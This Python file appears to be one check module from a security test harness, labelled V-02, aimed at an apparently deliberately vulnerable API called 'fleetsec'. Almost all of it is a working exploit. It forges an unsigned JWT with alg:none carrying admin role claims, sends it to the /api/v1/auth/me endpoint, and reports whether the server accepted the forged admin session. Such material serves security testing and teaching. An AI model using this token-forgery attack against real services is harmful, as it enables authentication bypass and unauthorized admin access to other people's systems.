"""V-02 Broken Authentication / JWT alg:none (CWE-345)."""

from __future__ import annotations

import json
import time

from common import b64url, http

VULN_ID = "V-02"
TITLE = "Broken Auth / JWT alg:none"


def exploit(ctx):
    header = b64url(json.dumps({"alg": "none", "typ": "JWT"}, separators=(",", ":")).encode())
    now = int(time.time())
    payload = b64url(
        json.dumps(
            {
                "sub": "3",
                "username": "admin.demo",
                "role": "admin",
                "iss": "fleetsec",
                "aud": "fleetsec-api",
                "iat": now,
                "exp": now + 3600,
            },
            separators=(",", ":"),
        ).encode()
    )
    forged = f"{header}.{payload}."
    resp = http("GET", ctx.url("/api/v1/auth/me"), headers={"Authorization": f"Bearer {forged}"})
    if resp.status == 200:
        data = resp.json() or {}
        if data.get("username") == "admin.demo":
            return True, f"unsigned alg:none token forged the admin session: {data}"
    return False, f"HTTP {resp.status}: {resp.body[:140]}"
